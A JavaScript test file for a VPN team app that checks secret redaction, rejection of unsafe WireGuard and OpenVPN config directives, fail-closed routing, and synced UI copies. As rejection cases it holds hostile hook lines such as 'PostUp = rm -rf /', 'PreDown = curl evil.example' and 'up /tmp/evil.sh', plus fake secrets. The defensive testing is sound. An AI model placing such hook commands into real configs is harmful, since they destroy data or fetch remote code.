// Tahap 0 tests: honest route status, fail-closed, .conf whitelist,
// canonical redaction with FAKE secrets only. Run: node tests/tahap0.test.js
const fs = require('fs');
const path = require('path');
const assert = require('assert');
const R = path.join(__dirname, '..');
const html = fs.readFileSync(path.join(R, 'web/index.html'), 'utf8');
const main = fs.readFileSync(path.join(R, 'windows/main.js'), 'utf8');
const kt = fs.readFileSync(path.join(R,
  'android/app/src/main/java/id/nova/museteam/TeamVpnService.kt'), 'utf8');

// Extract pure functions from the shared UI and eval with stubs.
function extract(name) {
  const start = html.indexOf('function ' + name + '(');
  assert(start >= 0, name + ' not found');
  let depth = 0, i = html.indexOf('{', start);
  for (let j = i; j < html.length; j++) {
    if (html[j] === '{') depth++;
    if (html[j] === '}' && --depth === 0) return html.slice(start, j + 1);
  }
  throw new Error('unbalanced ' + name);
}
const S = { accounts: [{ name: 'AkunRahasia' }], folders: [], rooms: [], projects: [] };
const t = k => k;
eval(extract('redactText'));
eval(extract('parseVpn'));

// --- redaction: fake secrets must not survive ---
const fakeKey = Buffer.alloc(32, 7).toString('base64');
const dirty = [
  'PrivateKey = ' + fakeKey,
  'token=sk-fakefakefake123456',
  'Authorization: Bearer abc.def.ghi',
  'Cookie: session=fakefakefake',
  'https://user:passw0rd@example.com/path?token=abc',
  'socks5://user:passw0rd@127.0.0.1:1080',
  'mail nova.fake@example.com ip 203.0.113.9 phone 081234567890',
  'jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signaturepart',
  'ghp_fakefakefakefakefake1234',
  'akun-42 AkunRahasia',
  '-----BEGIN PRIVATE KEY-----\nFAKEFAKE\n-----END PRIVATE KEY-----',
].join('\n');
const clean = redactText(dirty);
for (const leak of [fakeKey, 'sk-fake', 'passw0rd', 'session=fake',
  'nova.fake@example.com', '203.0.113.9', '081234567890',
  'eyJhbGciOiJIUzI1NiJ9', 'ghp_fake', 'AkunRahasia', 'FAKEFAKE'])
  assert(!clean.includes(leak), 'redaction leaked: ' + leak);

// --- WireGuard whitelist ---
const good = `[Interface]\nPrivateKey = ${fakeKey}\nAddress = 10.2.0.2/32\nDNS = 10.2.0.1\n[Peer]\nPublicKey = ${fakeKey}\nAllowedIPs = 0.0.0.0/0\nEndpoint = vpn.example.com:51820\n`;
const okMeta = parseVpn(good, 'x.conf');
assert(okMeta && okMeta.type === 'WireGuard' && !okMeta.error, 'valid conf rejected');
assert(!JSON.stringify(okMeta).includes(fakeKey), 'summary leaks key');
for (const bad of ['PostUp = rm -rf /', 'Table = off', 'SaveConfig = true',
                   'PreDown = curl evil.example']) {
  const m = parseVpn(good.replace('[Peer]', bad + '\n[Peer]'), 'x.conf');
  assert(m && m.error, 'dangerous key accepted: ' + bad);
  assert(!m.error.includes(fakeKey), 'error leaks key');
}
assert(parseVpn(good.replace('vpn.example.com:51820', 'vpn.example.com:99999'),
  'x.conf').error, 'bad endpoint port accepted');
assert(parseVpn(good.replace('0.0.0.0/0', '0.0.0.0/99'), 'x.conf').error,
  'bad CIDR accepted');
assert(parseVpn('x'.repeat(70000), 'x.conf').error, 'oversize accepted');
const ovpnBad = 'client\nremote vpn.example.com 1194\nup /tmp/evil.sh\n';
assert(parseVpn(ovpnBad, 'x.ovpn').error, 'ovpn up directive accepted');
const ovpnOk = parseVpn('client\nremote vpn.example.com 1194\nproto udp\n', 'x.ovpn');
assert(ovpnOk && ovpnOk.type === 'OpenVPN', 'valid ovpn rejected');

// --- honest status invariants in UI ---
assert(html.includes("rv.state=='verified'?'ON'"), 'ON must require verified');
assert(!html.includes("const on=vs=='menyala'"), 'old fake-ON header remains');
assert(html.includes('routeBump') && html.includes('gen!==S.route.gen'),
  'generation counter missing in UI');
assert(html.includes('routeBlocked(gen'), 'blocked path missing in UI');

// --- desktop fail-closed invariants ---
assert(main.includes("DEAD_PROXY='socks5://127.0.0.1:9'"), 'dead-end missing');
assert(!main.includes("wc.session.setProxy({mode:'direct'})"),
  'fail-load still forces direct');
assert(main.includes("state:'blocked'"), 'desktop blocked state missing');
assert(main.includes('gen!==ST.route.gen'), 'desktop generation guard missing');
assert(main.includes('function redactText'), 'desktop redaction missing');
// direct only when desired direct (applyRoute guard)
assert(main.includes("if(ST.route.desired=='vpn')"), 'applyRoute desired guard missing');

// --- Android invariants ---
assert(kt.includes('validateWireGuard'), 'android whitelist missing');
assert(kt.includes('AtomicInteger'), 'android generation missing');
assert(kt.includes('"blocked"'), 'android blocked state missing');
assert(!kt.includes('${e.message}'), 'android error may leak secret values');

// --- copies in sync ---
const copies = ['windows/web/index.html', 'apple/macos/web/index.html',
  'android/app/src/main/assets/web/index.html', 'apple/ios/MuseTeam/web/index.html'];
for (const c of copies)
  assert.strictEqual(fs.readFileSync(path.join(R, c), 'utf8'), html, c + ' out of sync');
assert.strictEqual(fs.readFileSync(path.join(R, 'apple/macos/main.js'), 'utf8'),
  main, 'mac main out of sync');

console.log('tahap0: all tests passed');
